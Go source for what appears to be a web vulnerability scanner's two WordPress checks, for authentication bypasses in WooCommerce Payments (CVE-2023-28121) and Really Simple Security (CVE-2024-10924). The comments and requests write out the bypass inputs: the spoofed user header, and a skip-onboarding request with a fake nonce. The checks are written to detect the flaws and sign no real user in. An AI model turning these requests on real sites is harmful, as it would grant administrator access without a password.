package apps

import (
	"bytes"
	"context"
	"encoding/json"
	"net/http"
	"net/url"
	"strconv"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() {
	engine.Register(WordPressWCPay{})
	engine.Register(WordPressRSSSL{})
}

const (
	ruleWPWCPay = "app.wordpress.cve-2023-28121" //nolint:gosec // a rule ID, not a credential
	ruleWPRSSSL = "app.wordpress.cve-2024-10924"
)

// wcpayHeader is the header WooCommerce Payments took the user a request
// runs as from, for its platform checkout.
const wcpayHeader = "X-WCPAY-PLATFORM-CHECKOUT-USER"

// WordPressWCPay checks WordPress sites for WooCommerce Payments'
// CVE-2023-28121 (5.6.1 and earlier, and the other branches before their
// fixes): any request carrying X-WCPAY-PLATFORM-CHECKOUT-USER runs as the
// user it names, for anyone: an administrator's account, without a
// password. Exploited widely.
//
// It asks the REST API who the request runs as (/wp-json/wp/v2/users/me),
// which must refuse it (401), then the same with the header naming user 1:
// an answer naming a user means the header signed the request in. It only
// reads.
type WordPressWCPay struct{}

func (WordPressWCPay) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.wordpress-woocommerce-payments",
		Name: "WordPress WooCommerce Payments authentication bypass (CVE-2023-28121)",
		Description: "On WordPress, asks /wp-json/wp/v2/users/me without credentials and with " + wcpayHeader +
			": 1: refused, then answered as a user, means the header signs a request in as anyone. It only reads.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "wordpress", "php", "auth"},
		Rules:         []string{ruleWPWCPay},
	}
}

func (WordPressWCPay) Run(ctx context.Context, env *engine.Env) error {
	for _, base := range wordpressBases(env) {
		if err := ctx.Err(); err != nil {
			return err
		}
		u := base.ResolveReference(&url.URL{Path: "wp-json/wp/v2/users/me"}).String()
		plain, err := env.HTTP.Get(ctx, u)
		if err != nil || plain.Response.StatusCode != http.StatusUnauthorized {
			continue
		}
		req, err := http.NewRequestWithContext(ctx, http.MethodGet, u, nil)
		if err != nil {
			return nil
		}
		req.Header.Set(wcpayHeader, "1")
		ex, err := env.HTTP.Do(req)
		if err != nil || ex.Response.StatusCode != http.StatusOK {
			continue
		}
		var me struct {
			ID   int    `json:"id"`
			Slug string `json:"slug"`
		}
		if json.Unmarshal(ex.Body, &me) != nil || me.ID == 0 {
			continue
		}
		ev := ex.Evidence()
		ev.Payload = wcpayHeader + ": 1"
		ev.Highlight = `"id":` + strconv.Itoa(me.ID)
		ev.Related = append(ev.Related, plain.Exchange("Without the header: not signed in (401)"))
		ev.Data = map[string]string{"user_id": strconv.Itoa(me.ID), "user": me.Slug,
			"shown": "the REST API answered who the request runs as with user " + strconv.Itoa(me.ID) + " (" + me.Slug +
				") for a request carrying only " + wcpayHeader + ": 1, and refused the same request without it"}
		env.Emit(finding.Finding{RuleID: ruleWPWCPay, Confidence: finding.ConfidenceCertain,
			Location: finding.Location{URL: u, Method: http.MethodGet, Parameter: wcpayHeader, ParameterIn: "header"},
			Evidence: ev})
	}
	return nil
}

// rssslSkip is Really Simple Security's two-factor onboarding step that
// skips setting a method up.
const rssslSkip = "reallysimplessl/v1/two_fa/skip_onboarding"

// rssslMissingUser is a user ID no site has: the step is sent it, so a
// vulnerable site signs no one in.
const rssslMissingUser = 2147480000

// WordPressRSSSL checks WordPress sites for Really Simple Security's
// CVE-2024-10924 (9.0.0 to 9.1.1, with two-factor authentication on): its
// onboarding step that skips setting a two-factor method up checked the
// sign-in nonce and ignored the result, then signed the request in as the
// user it named: anyone becomes any user, an administrator included.
//
// Where the REST index lists the step (two-factor is on), it sends the step
// a user ID no site has and a made-up nonce: a 200 that sets a
// wordpress_logged_in cookie (for no one) means the nonce isn't enforced,
// and any user's ID would have signed the request in as that user. 9.1.2
// refuses it. No real user is signed in.
type WordPressRSSSL struct{}

func (WordPressRSSSL) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.wordpress-really-simple-security",
		Name: "WordPress Really Simple Security two-factor bypass (CVE-2024-10924)",
		Description: "On WordPress with Really Simple Security's two-factor step in its REST index, sends the step a " +
			"user ID no site has and a made-up nonce: a sign-in cookie set for it means the nonce isn't checked. " +
			"No real user is signed in.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "wordpress", "php", "auth"},
		Rules:         []string{ruleWPRSSSL},
	}
}

func (WordPressRSSSL) Run(ctx context.Context, env *engine.Env) error {
	for _, base := range wordpressBases(env) {
		if err := ctx.Err(); err != nil {
			return err
		}
		index, err := env.HTTP.Get(ctx, base.ResolveReference(&url.URL{Path: "wp-json/"}).String())
		if err != nil || index.Response.StatusCode != http.StatusOK || !bytes.Contains(index.Body, []byte(`skip_onboarding`)) {
			continue
		}
		u := base.ResolveReference(&url.URL{Path: "wp-json/" + rssslSkip}).String()
		body := `{"user_id":` + strconv.Itoa(rssslMissingUser) + `,"login_nonce":"yawast-not-a-nonce","redirect_to":"/"}`
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, u, strings.NewReader(body))
		if err != nil {
			return nil
		}
		req.Header.Set("Content-Type", "application/json")
		ex, err := env.HTTP.Do(req)
		if err != nil || ex.Response.StatusCode != http.StatusOK || !bytes.Contains(ex.Body, []byte(`redirect_to`)) {
			continue
		}
		signedIn := false
		for _, c := range ex.Response.Cookies() {
			if strings.HasPrefix(c.Name, "wordpress_logged_in") {
				signedIn = true
			}
		}
		if !signedIn {
			continue
		}
		ev := ex.Evidence()
		ev.Payload = body
		ev.Highlight = "wordpress_logged_in"
		ev.Data = map[string]string{"user_id": strconv.Itoa(rssslMissingUser),
			"shown": "the two-factor step answered a made-up nonce for user " + strconv.Itoa(rssslMissingUser) +
				" (no such user) with a sign-in cookie: it signs in whichever user it's sent without checking the " +
				"nonce, so an administrator's ID signs in as the administrator"}
		env.Emit(finding.Finding{RuleID: ruleWPRSSSL, Confidence: finding.ConfidenceCertain,
			Location: finding.Location{URL: u, Method: http.MethodPost, Parameter: "login_nonce", ParameterIn: "body"},
			Evidence: ev})
	}
	return nil
}
